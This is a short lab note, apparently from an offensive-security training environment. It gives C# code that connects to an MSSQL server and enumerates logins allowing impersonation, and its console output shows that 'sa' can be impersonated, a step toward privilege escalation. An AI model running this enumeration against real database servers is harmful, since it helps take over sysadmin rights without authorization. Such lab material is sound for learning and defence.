# Enumerate which Logins allow Impersonation

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Data.SqlClient;

namespace SQLPE
{
    internal class Program
    {   
        static void Main(string[] args)
        {   
            string sqlServer = "mssqlsrv.xdrlab.local";
            string database = "master";
            string conString = "Server = " + sqlServer + "; Database = " + database + "; Integrated Security = True;";
            SqlConnection con = new SqlConnection(conString);

            try 
            {   
                con.Open();
                Console.WriteLine("Auth success!");
            }   
            catch
            {   
                Console.WriteLine("Auth failed!");
                Environment.Exit(0);
            }   
    
            String query = "SELECT distinct b.name FROM sys.server_permissions a INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id WHERE a.permission_name = 'IMPERSONATE';";
            SqlCommand command = new SqlCommand(query, con);
            SqlDataReader reader = command.ExecuteReader();
            while(reader.Read() == true)
            {   
                Console.WriteLine("Logins that can be impersonated: " + reader[0]);
            }
            
            reader.Close();
            
            con.Close();
        }   
    }   
}
```

```powershell
C:\> SQLPE.exe
Auth Success!
Logins can be impersonated: sa
```

The above shows the _sa_ login does allow impersonation
